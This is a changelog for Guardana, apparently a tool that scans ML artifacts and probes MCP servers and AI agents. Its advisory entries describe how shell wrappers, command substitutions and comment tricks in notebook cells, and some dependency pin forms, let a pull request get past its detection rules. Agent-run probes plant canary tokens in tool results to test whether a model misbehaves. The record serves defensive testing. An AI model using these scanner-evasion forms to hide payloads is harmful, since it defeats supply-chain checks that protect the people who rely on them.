- **Reject retries with different content under the same run id (#170).** Within the same project and environment, the collector returns `409` with `run <id> is already stored with different content; nothing was stored` for conflicting content, while identical retries receive `200` and `"duplicate": true`; previously, every retry received a duplicate acknowledgement and kept the stored run. Migration `0009` adds a column for content digests taken after redaction and environment labelling; run `guardana-collector migrate` after upgrading because `/readyz` returns `503` until then; comparison reads only the submitting project's and environment's runs; `compared` is `false` for duplicates stored without a digest before migration `0009`, `true` for matching duplicates and `null` for new runs; implementations of the collector's `Store` protocol must return `Added` (`stored`, `duplicate`, `not_compared`) from `Store.add` instead of a boolean and raise `ConflictingRunError` for differing content. Gate impact: May now fail: a pipeline submitting different content under an existing run id receives `the collector rejected this submission (HTTP 409)`, a warning by default and exit `8` when the profile sets `delivery.required`.

### Fixed

- **Reject blank agent-run canaries and report invalid YAML with the documented errors.** Agent-run rules now refuse `expect.canary` values of `''`, spaces or a tab at load with `'expect.canary' must not be blank`; these previously made the probe insert the planted token between every character of tool descriptions and canned results, leaving no readable payload and allowing a rule without `delivered_by` to grade the model as not having misbehaved; non-text canaries were already refused (1.0.2). A `--baseline` containing an unbuildable tagged scalar such as `version: !!int high` or non-UTF-8 bytes now reports `invalid baseline <path>` and exit `3` instead of an internal error (exit `5`); suite files read by `guardana case add` and taxonomy catalogues report their documented errors for the same input. YAML nested beyond the reader's limit, such as 5000 nested lists, now reports that the document nests deeper than a YAML reader can follow instead of an internal error (`RecursionError`, exit `5`): a rule file under `--rules` or a profile's `rules.paths` produces a warning naming the file and a rule load error (exit `2`); `guardana pack lock --check` exits `3`; `--baseline` exits `3`. Gate impact: these inputs now exit `2` or `3` instead of `5`; a gate that failed still fails. May now fail: a rule file whose agent-run rule sets a blank `expect.canary` is now a rule load error.
- **Report `inconclusive` naming the HTTP status for unread or unparsed handshake refusals in `guardana.mcp.session_binding`.** Since `0.39.0`, when discovery lists no older revision, an HTTP `400`, `404` or `405` reply to the probe's single `initialize` over the `2025-11-25` wire could mark the server modern-only and leave `session_binding` silent even though the body could still hold another JSON-RPC error and the server could still hand out sessions over `2025-11-25`. Such a reply now counts as modern-only only when its body was read whole and is plain text (including empty) or a JSON object without an `error` member. A body longer than or cut at the 4 MiB reply limit, lost to a failed read, JSON that could not be parsed, or an event stream not holding exactly one complete response now leaves the question unanswered, and `session_binding` reports `inconclusive` naming the HTTP status. May now fail: with `fail_on_inconclusive` on, a probe of such a server that passed now ends `indeterminate`.

## [1.0.2] - 2026-10-30 — the second patch release

### Fixed

- **Refuse malformed rule and lock files with file-specific diagnostics.** Tagged scalars PyYAML cannot build, read through `--rules` or a profile's `rules.paths`, now produce a warning naming the rule file and a recorded rule load error; scans end `indeterminate` with exit `2` instead of exit `5`. (#246) Agent-run rules with a non-string `expect.canary`, such as `canary: on`, are now refused at load; these previously made `guardana rules --rules <dir>` and `guardana scan <tree> --rules <dir>` exit `5`. Prompt and scenario rules still accept any `canary` value because the probe replaces it with the planted token; verdicts for rules that load are unchanged. `guardana pack lock --check <lock>` now refuses unbuildable tagged scalars and invalid UTF-8 with exit `3` instead of exit `5`, and its YAML syntax errors also name the file. Gate impact: a scan that stopped with exit `5` on such a rule file now ends `indeterminate` (exit `2`), and `guardana pack lock --check` on such a lock file exits `3`; a gate that failed still fails.

## [1.0.1] - 2026-10-29 — the first patch release

### Changed

- **Limit Dependabot base image proposals to Python `3.13`, the newest version CI tests.** `.github/dependabot.yml` ignores `python` image versions `>= 3.14` for `deploy/docker`; digest updates still arrive (#240). Previously, Dependabot proposed `python:3.15-slim-bookworm` (#217).
- **Pin uv to `0.13.6` in release and reproducibility workflows.** Every `setup-uv` step in `.github/workflows/release.yml` and `.github/workflows/reproducibility.yml` names the version used to build `1.0.0`, and a test requires both workflows to name the same exact version. Previously, neither named a version; because `reproducibility.yml` checks the release out under `release/`, `setup-uv` found no `pyproject.toml` and installed the latest uv.
- **Require a release title before release tooling runs.** `scripts/release.py` now requires `--title` to be one non-empty line, checked before anything runs, and writes `## [X.Y.Z] - DATE — <title>` into the release commit; `--dry-run` prints that heading. Previously, the heading had no title, and the `1.0.0` title was added after the tag in a later commit (#237).
- **Skip reference pack approval when PyPI already serves identical files.** `.github/workflows/release.yml` adds `reference-pack-on-pypi` to compare the attested reference pack with PyPI outside the `pypi` environment using `scripts/check_pypi_digests.py --classify`; `--classify` prints one `RESULT` line, `new`, `identical`, `differ` or `unreadable`, and exits `0`, `3`, `1` or `2`, respectively. `publish-reference-pack` asks for approval only for new files or unreadable PyPI; identical files skip it, and differing files fail the comparison job so nothing is published. Previously, every release waited for a second reference pack approval, including `1.0.0` when PyPI already served identical files (#238).
- **Update the collector container image to FastAPI `0.162.0` from `0.143.0`.** `deploy/docker/collector-requirements.txt` is regenerated from `uv.lock`. `guardana-server` still requires `fastapi>=0.143.0`, so installing from PyPI is unchanged. Gate impact: none.

### Fixed

- **Keep `CITATION.cff` aligned with the released version.** `scripts/bump_version.py` now rewrites its `version`, sets `date-released` to the day of the bump, and lists the file in `--dry-run`. Previously, no release step wrote it, so it stayed at `0.26.0` and `2026-09-20` through `1.0.0rc5` (#214).
- **Invalid UTF-8 in a profile now names the file and refuses the command.** The profile loader raises `ProfileError` instead of leaking `UnicodeDecodeError`; `scan --profile`, `recipe lock` and `recipe run` exit `3` before a run starts. Previously `recipe run` could report an internal error (exit `5`), while scan and lock printed a codec error without the profile path. May now fail: these commands still refuse the invalid input, but `recipe run` returns `3` instead of `5`.
- **Malformed YAML configuration uses each loader's documented error instead of escaping as an internal error.** Non-text unknown keys are rendered as text, and invalid tagged scalars retain their source context and filename in profiles, recipes and locks, contracts, pack manifests, rules, fixtures and adapters. `scan --profile`, `recipe lock` and `recipe run` refuse malformed profiles with exit `3` before starting a run. No verdict or valid configuration changes. ([#196](https://github.com/guardana/guardana/issues/196))
- **Reject directory destinations before writing files in place.** The writers behind `--write-baseline` and every other command that writes a file in place now name the destination in the error; `guardana scan --write-baseline` leaves an existing directory unchanged, as before, and on POSIX a read-only directory destination produces a directory error instead of a permission error. On Windows, a failed replace no longer leaves a read-only staging file `.<name>.<random>.tmp` beside the directory or names it instead of the destination (#209); cleanup failures never replace the original error, and the exit code stays `3`. Gate impact: none.
- **Fix configuration pin matching in guardana-rules rule `guardana.supply_chain.malicious_dependency`.** Before, the rule read every `.txt`, `.toml`, `.lock`, `.cfg` and `.in` file line by line and matched `name==version` anywhere on a line, so an `osv-scanner.toml` ignore reason spelling `torch==2.2.0` produced three findings (#210). In `.toml` and `.cfg` files, it now reads every configured value, including inline tables and commands such as `pip install`, except values of prose keys such as `description`, `summary`, `reason`, `comment` and `note`, listed in `docs/usage-scan.md`; comments are excluded, files that do not parse are still read whole, and previously missed declarations using only a table key, such as `[tool.poetry.dependencies.<name>]`, or an exact version in an inline table, such as `<name> = { version = "8.3.41" }`, are now matched. `.txt`, `.in` and `.lock` files and `Pipfile`, `environment.yml`, `environment.yaml`, `conda.yml` and `conda.yaml` are read as before. May now pass: a scan whose only `malicious_dependency` finding came from a pin in a prose key or a comment of a `.toml` or `.cfg` file. May now fail: a scan of a project that declares an advisory-listed release only in an inline table or as a table key.
- **Close every caught `urllib.error.HTTPError` after reading its body.** This covers collector reporting, the MCP probe's HTTP transport and authorization discovery, the judge evaluator, endpoint and A2A targets, and failed-request messages; some paths previously left responses to garbage collection, which Python `3.14` reports as a `ResourceWarning` (#242). A failing `close()` never replaces the original outcome; verdicts, exit codes and messages do not change. Gate impact: none.
- **Read more shell command forms with `guardana.supply_chain.notebook_payload`.** The rule reads scripts behind shell grammar words (`do`, `then`, `{`, `!`, `function NAME`), wrappers (`eval`, `timeout`, `xargs`, `stdbuf`, `ionice`, `chrt`, `taskset`, `setsid`, `doas`) and command substitutions (`$(...)` and backquotes), quoted or not; it reads `!!cmd` as the command it runs, treats `#` as a comment only when it starts a word, and reads a program passed to `python -c` as Python. Commands whose program is known only when the cell runs (`$cmd`, `{cmd}`, `$(...)`) are inconclusive (LOW), as listed in the rule catalog; `{sys.executable}` is read as the kernel's Python. May now fail: more cells name local scripts (LOW), a `python -c` program can raise a HIGH finding, and a cell with a computed command makes the scan end `indeterminate` (exit `2`).

### Documentation

- **You can now rely on the documented rule inputs, waiver updates, digest behaviour, recording support and verification limits.** The hallucinated-package rule also reads `requirements*.txt` and `pyproject.toml`, not lockfiles. `guardana baseline update` can remove waivers on a `--target` run. `profile_digest` also excludes `delivery.required`. Setting `hash_identifiers: false` changes redaction placeholders but never a `case_id`'s digest. Exchanges are kept for `EndpointTarget` subclasses and `SeededTarget`; `RecordedTarget` keeps none. A YAML rule's `requires` must include `chat`. Reaching a bound turns a pass into inconclusive and leaves an established failure standing. The `guardana.core.formats` readers are outside the supported surface. `guardana plan probe` has no `--api-key-env`. Regrading reuses replies only for rule ids and messages a recording holds. Container CI examples forward the commit and CI provider variables. The bundled example in `README.md` requires a source checkout, and its SARIF scan names `--profile guardana.yaml`. No behaviour changes.
- **You can follow [Adopt Guardana in your project](docs/adopt-guardana.md) to add Guardana to an existing repository and pipeline.** The guide puts installation, profile selection, waiver review, CI gates, application checks and evidence collection in order, with beta and optional steps marked. No behaviour changes.
- **Added a [note](https://guardana.dev/notes/release-gate-evidence-1-0-0) recording the release gate evidence on the `1.0.0` commit for the engineering criteria (#144).**
- **Jump directly to headings when opening guardana.dev documentation at an anchor.** Smooth scrolling applies only after the reader interacts with the page, and never under `prefers-reduced-motion: reduce`. Previously, at 400 px, smooth scrolling targeted a position computed before web fonts loaded and could leave the heading under the sticky mobile menu (#228).
- **Document that `fail_on_inconclusive: true` leaves unverified results `indeterminate` (exit `2`).** The example comment in `docs/profiles.md`, plus `docs/usage-probe.md`, `docs/usage-scan.md` and `docs/architecture.md`, now agree with the table in `docs/profiles.md`; they previously said it fails the gate. `docs/architecture.md` also states that CLI exit codes come from `gate_outcome()` and that `gate()` is its boolean form. No behaviour changes.
- **Document patch releases for compatible corrections that remove false findings without changing a severity.** `docs/compatibility.md` states that their changelogs name the gates that may now pass; lowering a severity remains a minor release (#239).

### Security

- **Notebook and dependency scan bypasses fixed.** In `guardana-rules` `<= 1.0.0`, `guardana.supply_chain.notebook_payload` missed shell command forms in notebook cells, including grammar words, wrappers such as `eval` and `timeout`, command substitutions, `!!cmd` and a program passed to `python -c`, treated a `#` mid-word as the start of a comment, hiding the rest of the line, and read computed commands as clean. `guardana.supply_chain.malicious_dependency` missed advisory-listed releases declared as a table key or an inline-table exact version in `.toml` and `.cfg` files. A pull request author controlling those files could make a scan pass. These medium-severity issues are patched in `1.0.1`; the `### Fixed` entries describe the fixes. ([GHSA-cw6w-69jr-2prq](https://github.com/guardana/guardana/security/advisories/GHSA-cw6w-69jr-2prq))

## [1.0.0] - 2026-10-27 — the first stable release

1.0.0 is Guardana's first stable release. The [compatibility promise](docs/compatibility.md) covers the supported surface: incompatible changes require a major release, and every 1.x release reads earlier persisted documents. The engine and built-in rules, Python verification API, extension API, `scan` and `diff` are stable. `probe`, `grade`, `analyze-trace`, `monitor`, the optional collector, quality suites with deterministic assessors and repository recipes remain beta; judge-graded suites and judge-error correction remain experimental ([product status](docs/product-status.md)). See the [known limitations](docs/product-status.md#known-limitations) and [published maintainer-run proofs](docs/product-status.md#stable-release-criteria).

**Upgrading from 0.41:** Read the 1.0.0rc3 "Changed — breaking" section: the collector's `/docs`, `/redoc` and `/docs/oauth2-redirect` routes return 404, a `rules.include` pattern matching no registered rule exits 3, and a scanned target's own `.guardanaignore` cannot exclude a file a model loader reads. Read the 1.0.0rc4 "Changed — breaking" section: stdio MCP server references include the full command as `mcp+stdio://<executable>#argv-<digest>`, and native trace readers refuse traces without span records or with a record missing a schema-required field. Check the "May now fail" notes in 1.0.0rc2 through 1.0.0rc5. The default `llm_judge` prompt version is `2026.1` from 1.0.0rc2, so a calibration recorded for `llm_judge@2025.1` no longer applies. 1.0 reads saved runs and baselines from 0.41; `guardana run migrate` reads every earlier run schema.

### Added

- **Add three required jobs to the manually dispatched `.github/workflows/proofs.yml`; the summary requires their records.** `retrieval-pilot` installs the checkout application beside PyPI `guardana-cli`: offline, the fixed application passes without coverage shortfall; each broken mode fails only its intended check, naming every leaked document and order. `regression-loop` saves a failed and an incomplete run, shows the redacted regression still graded differently, regrades the kept recordings, gates the regression with `guardana diff`, promotes it with `guardana case add` and tests the promoted pair; runs, recordings, reports and the suite are uploaded. `recovery-runbooks` proves the documented migration and Compose restore commands with PyPI packages and the published collector image, reading synthetic data back per tenant. Pilot and deployment files must match the supplied version's tag; claimed network cuts require canaries. No package changes.
- **Attach build-provenance bundles to the GitHub Release.** One keyless Sigstore attestation covers the five packages' wheels and sdists in `guardana-<version>.sigstore.json`; the reference pack has its own attestation in `guardana-reference-pack-<pack version>.sigstore.json`, using its independent version. Bundles start with the first release after `1.0.0rc5`; `1.0.0rc5` and earlier have none. A missing or empty bundle fails the release job.
- **Add the Atheris fuzzing workflow in `.github/workflows/fuzz.yml`.** It runs `fuzz_artifacts`, `fuzz_trace` and `fuzz_profile` for `120` seconds each on Linux x86_64 with Python `3.12`. It runs on every push to `main`, on pull requests that change `fuzz/`, weekly and on manual dispatch. A crash fails the job and prints its input in the log; no crash file is uploaded.
- **Add the Scorecard workflow in `.github/workflows/scorecard.yml`.** It runs `ossf/scorecard-action`, pinned by commit SHA to `v2.5.0`, on every push to `main`, on branch-protection changes, weekly and on manual dispatch. It publishes results to the OpenSSF API for the README badge, uploads them to GitHub code scanning and retains the SARIF workflow artifact for `30` days.

### Changed

- **Route the release commit through a pull request and create a signed, verified tag.** `scripts/release.py` puts the release commit on a `release/vX.Y.Z` branch, opens a pull request into `main` and squash-merges it only after the checks `main` requires pass, using `--match-head-commit` to name the checked commit. It checks that the merge commit holds that commit's tree, waits for green CI on the merge commit and creates the tag there with `git tag -s`. It pushes the tag only after `git tag -v` verifies the signature; any step it cannot complete or check stops the release before a tag is pushed.
- **Require hashes when installing the Guardana wheels built inside both container images.** Each build writes the digests of its local wheels and installs them with `--require-hashes`; third-party wheels already use hashes exported from `uv.lock`. Every `pip install` in both images now uses hash-checking mode. This checks that installed wheels match those built in that step; it adds no check against an outside source.
- **Configure OSV-Scanner for the deliberately vulnerable fixture in `examples/vulnerable-model/`.** Its pins, `ultralytics==8.3.41`, `transformers==4.57.0` and `torch==2.2.0`, must trigger Guardana's dependency rules; nothing there is installed. `examples/vulnerable-model/osv-scanner.toml` ignores the `39` advisories on those pins, each with that reason. OSV-Scanner and Scorecard's `Vulnerabilities` check do not report the fixture as a known vulnerability of the project.
- **Align package classifiers and page statuses with the maturity table.** `guardana-core`, `guardana-rules`, `guardana-report` and `guardana-cli` use `Development Status :: 5 - Production/Stable`; `guardana-server` remains `Development Status :: 4 - Beta`. Product prose no longer describes a candidate phase; a test rejects candidate wording and claims in product prose that Guardana has not reached 1.0 once the version is final.

### Fixed

- **Unread notebook shell commands now produce inconclusive findings.** Since `1.0.0rc3`, a line `shlex` refuses for a reason other than an unclosed quote but a shell still runs, such as one ending in a backslash, was split on whitespace, and a `-c` program nested more than four levels deep was not read; either could leave a local script unreported while the cell looked clean. Both now produce a `low` inconclusive finding and an `unexamined_component` coverage shortfall naming the notebook. May now fail: affected notebook scans end `indeterminate` (exit `2`) where they could exit `0` before.

### Documentation

- **Document feature and field availability for integrations.** New options, API parameters and payload fields name their first Guardana release and the applicable schema or API version, with older-input behaviour stated alongside them. The README links this convention and the compatibility matrix. The `jq` saved-run reader now accepts schema 18, matching current saved runs, and product status names the existing Python recording-grading API.
- **Readers can now find the [security runbook drill](https://guardana.dev/notes/security-runbook-drill) note (#142).** The maintainer exercised a made-up report, TestPyPI release and withdrawal, disclosure on paper, and cleanup. Commands, results and lessons are recorded; no real Guardana release was touched. Product status and the roadmap now identify all six published proofs.
- **Updated release and proof documentation after 1.0.0rc5.** Product status, the roadmap and compatibility cover five required candidates and their gates; reproducible builds uses the `1.0.0rc5` run; and product status, the roadmap and the two proof notes describe the 1.0.0rc5 proofs.
- **Correct usage-probe, usage-contracts, profiles, deployment and usage-collector documentation.** Probe documents refusal of unset or empty token variables, silence from `cache_scope` over `2025-11-25`, and inconclusive task listings unless an unknown method is reported as JSON-RPC `-32601`. Contracts documents assertion severity and its `high` default. Profiles states that strict inconclusive handling leaves runs `indeterminate` (exit `2`). Deployment waits for readiness after restore and explains timeout behaviour. Collector counts four refusals and explains partial rollback, exit `1`, reapplying migrations and permanent label loss. No behaviour changes.
- **Readers can now find notes on the [retrieval pilot](https://guardana.dev/notes/retrieval-pilot-poisoned-document-and-tenant-filter), [regression loop with a redacted regression](https://guardana.dev/notes/regression-loop-with-a-redacted-regression) and [collector recovery runbooks](https://guardana.dev/notes/collector-recovery-runbooks).** The proofs passed against 1.0.0rc5 ([workflow run](https://github.com/guardana/guardana/actions/runs/40005613709)). Product status and the roadmap now identify the published proofs.
- **Remove unsupported examples and claims (#160).** The README and landing-page staging output is removed because no test produces it; the README drops the unsupported claim of additional artifact formats compared with ModelScan and picklescan, and product status drops the claim that `scan` is the most mature component. A test runs the README's sample scan of `examples/vulnerable-model` (12 findings, 19 rules run, exit 1) and the two `plan probe` estimates shown on `docs/usage-plan.md` and the landing page, and fails when a shown line is not printed.
- **Document severity as part of compatibility (#156).** The generated rule catalog adds a `Default severity` column and lists every condition under which a finding carries another severity, higher or lower. Raising a default or conditional severity requires a major release. Restoring the documented severity is a patch. Lowering a severity requires a minor release whose changelog names the gates that may now pass. No rule behaviour changes.

### Security

- **Manifest dependency matching now takes linear time.** `malicious_dependency._EXACT_PIN` in `guardana-rules` previously backtracked quadratically on crafted lines, allowing one text file to stall a scan through the default `MaliciousDependencyRule`. Possessive horizontal whitespace and an extras group that excludes `[` preserve existing matches. ([GHSA-42p6-v3q4-959q](https://github.com/guardana/guardana/security/advisories/GHSA-42p6-v3q4-959q))
- **MCP authentication challenge parsing now takes linear time.** `_mcp_authorization._CHALLENGE_PARAM` in `guardana-core` previously backtracked quadratically on crafted `WWW-Authenticate` headers, allowing an adversarial HTTP endpoint to stall a probe. Word boundaries and possessive quantifiers preserve parsed parameters. ([GHSA-42p6-v3q4-959q](https://github.com/guardana/guardana/security/advisories/GHSA-42p6-v3q4-959q))
- **Notebook shell tokenising now bounds use of the quadratic parser.** `notebook_payload` in `guardana-rules` previously allowed crafted `.ipynb` cells to stall scans through quadratic `shlex` processing. Shell lines and `%alias_magic` arguments longer than `32,768` characters are not passed to `shlex` and now make the cell inconclusive; shell lines produce a `low` finding and an `unexamined_component` coverage shortfall naming the notebook, while scripts found by whitespace splitting remain named and shorter input is tokenised as before. May now fail: affected notebook scans end `indeterminate` (exit `2`) where they could exit `0` before. ([GHSA-42p6-v3q4-959q](https://github.com/guardana/guardana/security/advisories/GHSA-42p6-v3q4-959q))

## [1.0.0rc5] - 2026-10-20 — the fifth release candidate

### Changed

- **Require the four Windows first-run cells in `.github/workflows/proofs.yml`, alongside Linux and macOS.** Windows Server 2025 cells cover Python 3.11 and 3.13 with pip and uv; the Windows job no longer continues on error, and the summary requires these cells to pass. One starter README line remains a recorded known difference: `guardana diff` displays `model\weights.pkl` where the README shows `weights.pkl`, because runs written on Windows keep backslash paths (#167). The proof accepts this line only when everything before the file name matches exactly and the Windows path ends in the same file name; a different verdict, severity, rule or file still fails the step. The difference is retained in the cell’s `known_differences` record and listed in the run summary. No package changes. May now fail: a proofs run whose Windows cells do not pass every other step.

### Fixed

- **The Reproducibility workflow requires a reference pack published by the release.** A check that started before PyPI listed a reference pack the release had just published could report it `NOT PUBLISHED` and pass without rebuilding it. `.github/workflows/reproducibility.yml` now reads the release run's jobs and passes `--pack-published` to `scripts/reproduce_release.py` when `publish-reference-pack` succeeded; a reference pack version PyPI does not list is then `NOT CHECKED` with exit status `2`. This changes no package. May now fail: the Reproducibility job when the release published the reference pack and PyPI does not list it yet; run it again by hand once PyPI lists it.
- **`guardana.supply_chain.pickle_opcode` treats raw tensor storage beside `data.pkl` as data.** Storage whose first bytes parsed as pickle opcodes hiding an import's operands previously caused an unverified file and a coverage shortfall. Such storage is now data. Scans of such checkpoints that ended `2` now end `0`. Storage is still reported when it holds a pickle with a dotted-name import, a `PROTO` header with hidden operands or a read cut short, or an archive. A member any zip reader shows as `data.pkl` is read as a pickle.
- **`guardana analyze-trace` identifies coverage shortfalls on stderr.** Each shortfall previously printed as `error: <detail>` even though the run's `errors` list was empty. It now prints as `coverage missing (<kind>): <name>: <detail>`. Exit `2` and the saved run are unchanged.
- **MCP manifest pins demand coverage.** A pin approved for another server or an unusable pin previously left the manifest `inconclusive`, allowing exit `0` with a lenient profile. `--mcp-pin` also allowed exit `0` when the profile excluded `guardana.agent.mcp_server_manifest`. A pin that cannot be compared now records a `demanded_check` coverage shortfall and ends the run `indeterminate` (exit `2`) whatever `fail_on` says. This includes pins approved for another server, naming no server or unusable, supplied through `--mcp-pin`, the profile's rule config or `approved=` in Python. `--mcp-pin` also demands coverage when the rule is left out of the profile or the run does not finish it, with a warning on stderr. Without a pin, unverified drift stays `inconclusive`. May now fail: `probe --mcp … --mcp-pin` with a lenient profile exits `2` instead of `0` when the pin is for another server, unusable, or the manifest rule does not run.
- **MCP outputs cannot overwrite files named by the stdio command's arguments.** `--write-mcp-pin PATH` and `--output PATH` previously could overwrite such files, including the server's own script. They now exit `3` before anything is written or the server started when `PATH` is an existing file named by an argument of the stdio `--mcp` command. An argument joining an option and a path, such as `--config=conf.json`, is not recognised as a file. May now fail: those commands exit `3` instead of overwriting the file.
- **`Budgets` built in code validates counted ceilings at construction.** Zero or negative request, token and rate ceilings previously constructed, as did a bool, a float or NaN. A counted ceiling below `1` now raises `ValueError`; one that is not a whole number raises `TypeError`. The CLI and profiles already refused these values. This amends the 1.0.0rc4 entry "The Python facade validates `FailOn` and `Budgets` at construction". May now fail: Python code that builds such a `Budgets` raises at construction.
- **`guardana calibrate` names third-party evaluators whose own code raises.** Such failures previously exited `5` with a message calling them a Guardana defect, while an evaluator raising `typer.Exit(0)` could exit `0` with nothing measured. They now exit `5` with a message naming the evaluator and its distribution. Nothing is measured or recorded, and the exception text is not printed. This includes `SystemExit` and `typer.Exit`. Built-in evaluators and judges built from the profile still report a Guardana defect. Endpoint and budget failures keep exit codes `4` and `6`. May now fail: an evaluator ending the process with exit `0` now ends `calibrate` with `5`.
- **`baseline update` removes waivers for deleted files within the scanned tree.** A deleted file's waiver previously stayed kept as unknown and needed removal by hand. On a path run, it is now removed when the file no longer exists under the scanned path and its directory still does, and is listed as `removed: <fingerprint> (<rule>) — <location> is no longer in the scanned tree`. Waivers remain kept as unknown when the file exists but was not listed, its directory is missing, the run uses `--target`, or the rule did not run. This amends the 1.0.0rc4 entry "`baseline update` retains waivers outside the run's proven scope".
- **`probe --mcp` refuses an stdio command that cannot be split into a program and its arguments.** An unbalanced quote previously caused exit `5` with an internal-error message. It now exits `3` before anything starts, with `error: the --mcp command cannot be split into a program and its arguments: No closing quotation`. The message does not repeat the command, whose arguments may hold a secret.

### Documentation

- **Corrected release and conformance documentation after 1.0.0rc4.** Product status, the roadmap and compatibility cover four required candidates and their gates; product status and the roadmap update the published proofs and milestone scope; reproducible builds uses the `1.0.0rc4` run; and the conformance kit marks helpers outside the supported surface and gives exact-version pinning advice.

## [1.0.0rc4] - 2026-10-16 — the fourth release candidate

### Added

- **Run maintainer proofs against published PyPI packages with the manually dispatched `.github/workflows/proofs.yml` workflow.** Supply a version and optionally a reference-pack version; the checkout supplies only proof scripts. Twelve clean-install runs cover Linux, macOS and Windows, Python 3.11 and 3.13, and pip and uv. They follow the install guide, verify the network cut with a canary, check every generated starter README command against its stated exit code and output, apply its edit, and check both saved runs. Customization proofs cover reference-pack admission, validation, locking, scanning, package tests and supported-surface conformance; a conformance-kit row shown by the pack’s rule declarations to cover nothing it ships is not applicable and does not block the proof, and any other row that cannot run is not exercised, leaving the record incomplete, never passed. JSON artifacts capture commands, exit codes and output excerpts; installer reports show Guardana files’ files.pythonhosted.org origins and SHA-256 hashes. The summary passes only when every expected record exists and passed.

### Changed — breaking

- **Stdio server references distinguish the full command without exposing credentials.** Commands with arguments previously shared the executable's reference; they now use `mcp+stdio://<executable>#argv-<digest>`, while a bare executable keeps `mcp+stdio://<executable>`. Secret-named flag and variable values, sensitive header values, embedded secret assignments and URL userinfo are withheld, including inside flag values. Rewrite existing pins for commands with arguments using `--write-mcp-pin`; `diff` against an older run sees a different target. May now fail: `probe` exits `2` for the declined pin until it is rewritten. ([GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm))
- **Native trace readers require span records and schema-required fields.** The reader previously accepted an uncut trace with no spans or treated missing required fields as unknown. It now refuses that empty trace and a record missing `delegations[].actor`, `delegations[].boundary`, `consents[].client`, `policy_decisions[].action`, `approvals[].action` or `effects[].action`. Update producers to emit the required fields and regenerate affected traces with span records. May now fail: `analyze-trace` and `trace inspect` exit `3` for these inputs.

### Changed

- **The reference pack is now version `0.1.3`.** Its README changed after `1.0.0rc3` attached reference pack `0.1.2` to its GitHub Release. Each changed pack gets a new version so different archives never share a version.
- **The Python facade validates `FailOn` and `Budgets` at construction.** Previously accepted invalid values now fail construction: `FailOn` requires `min_confidence` within [0, 1], excluding NaN and infinities, and `min_graded_share` within (0, 1]; `Budgets` refuses non-finite or negative durations. Validate these values before constructing either object. May now fail: Python construction of `FailOn` or `Budgets` with these invalid values.
- **`trace inspect` exposes unreadable records in JSON and text.** JSON previously omitted `unreadable_records`; it now includes that field, and text output notes records that could not be read. May now fail: nothing.
- **`guardana new-pack` generates supported package imports and a bounded core dependency.** Earlier scaffolds used unsupported imports and loaded rules before registering their taxonomies; generated package code now uses supported `guardana.core` names, including `Registry.load_yaml_rule_dirs` and `TaxonomyRef`, and tests register the pack's taxonomies first. `pyproject.toml` pins `guardana-core>=<the version that wrote it>,<next minor>` because the target still uses `read_source`, which is outside the supported surface. May now fail: nothing.

### Fixed

- **`guardana scan`, `guardana diff` and `guardana doctor` now complete on Windows when piped or redirected output contains characters unavailable in the ANSI code page.** Guardana switches stdout and stderr to UTF-8 before the command runs if their encoding is not UTF-8, preventing `UnicodeEncodeError` failures on `✖`, `✓` or scanned file text. Windows CI jobs that previously ended with internal-error exit code 5 now return the run’s own code, such as 0, 1 or 2, which may change gate results. Found in the maintainer’s [proof run on windows-2025](https://github.com/guardana/guardana/actions/runs/38657608072).
- **`rule test` classifies fixtures using the run's grading outcome.** It previously misclassified recorded cases that were never graded or a suite that declined to conclude; either outcome now makes the sample `inconclusive`. May now fail: `rule test` exits `1` when a fixture's expected classification differs from the corrected result.
- **The GitHub Action requires a successful installation and SARIF from its scan.** Installation or missing-output failures previously could pass; installation now has a separate failing step, and the scan writes SARIF through `--output`. Exit `0` or `1` counts only beside SARIF this scan wrote, and `fail-on-findings` accepts only `true` or `false`; input names and defaults are unchanged. May now fail: `scan` exits `3` for a destination it reads or cannot create, and the Action step fails for invalid input or missing fresh SARIF.
- **Admitted extension code cannot end a command successfully with `SystemExit`.** Extension code previously could terminate the command with `0`; `SystemExit` is now recorded like other exceptions during discovery, applicability, `rule test` fixtures or replay, and `calibrate`. May now fail: `scan`, `probe` and `analyze-trace` exit `2` under default error gating instead of ending successfully.
- **Probe, grading and fixture outputs cannot replace command inputs.** `--write-mcp-pin`, `grade --output`, `probe --output` and `rule test --write-corpus` previously could overwrite files the command reads. They now refuse before sending or reading anything when the destination is the profile, a rule file, a suite dataset, a pin or registry entry, or a file the profile names. Choose another destination. May now fail: `probe`, `grade` and `rule test` exit `3` for these collisions.
- **`--write-mcp-pin` honours probe budgets.** Reaching a budget previously could still leave a pin; the command now writes no pin when a budget is reached. May now fail: `probe` exits `6` instead of writing the pin.
- **Installed output formats must return more than whitespace.** A whitespace-only result previously counted as output; it now fails like an empty result. May now fail: commands writing an installed format, including `scan`, `probe`, `grade` and `analyze-trace`, exit `8` for whitespace-only output.
- **`baseline update` retains waivers outside the run's proven scope.** A waiver previously could be removed when its rule did not run or its file was not listed; it is now retained and listed as `kept: … unknown`. Effective waiver counts also account for expiry. May now fail: nothing.
- **`baseline verify` treats blank review fields as unreviewed.** Whitespace previously could satisfy the review check; a blank or whitespace-only reason or approver now leaves the waiver unreviewed, with only the reason checked for v1. Supply meaningful review fields before verification. May now fail: `baseline verify` for waivers with these unreviewed fields.
- **`calibrate --max-ece` accepts only finite values within [0, 1].** Invalid thresholds previously could pass validation; non-finite and out-of-range values are now refused. May now fail: `calibrate` exits `3` for these values.
- **Duration parsing refuses values that overflow to infinity.** An overflowing duration previously could pass as a usable value; it is now refused. Choose a finite duration. May now fail: `guardana` exits `3` for an overflowing duration.
- **`run migrate` verifies that its result loads before writing it.** Migration previously could write a document the reader would reject; the migrated document is now read back first, and a failed check writes nothing. May now fail: `run migrate` exits `3` when its result would not load.
- **Collector ingest requires every mandatory v8 envelope field.** A v8 submission previously could omit required content; missing `findings`, `unverified`, `errors` or `summary` now causes a refusal naming the field. Send all required fields; v2–v7 are unchanged. May now fail: collector ingest returns HTTP `422` for an incomplete v8 envelope.
- **`key create --expires-in-days` requires at least one day.** Values below 1 previously could create a key; they now store nothing. Choose an expiry of at least one day. May now fail: `key create` exits `3` for a value below 1.
- **`finding list --environment E` filters findings and run counts to that environment.** Environment filtering previously could include findings from elsewhere or apply the limit too early; filtering now happens before the limit, and run counts are per environment. May now fail: nothing.
- **`key list` shows expiry and the key's current state.** The listing previously did not distinguish every expiry state; each key now appears as `active`, `expired` or `revoked`, with its expiry. May now fail: nothing.
- **`diff` pairs a probe with the grade of its kept exchanges when IP addresses are redacted.** Under `privacy.redact_ip_addresses: true`, a redacted target location previously made every finding appear both new and resolved, producing a false exit `1`. A finding location redacted from the run's target is now treated as that target. May now fail: nothing.
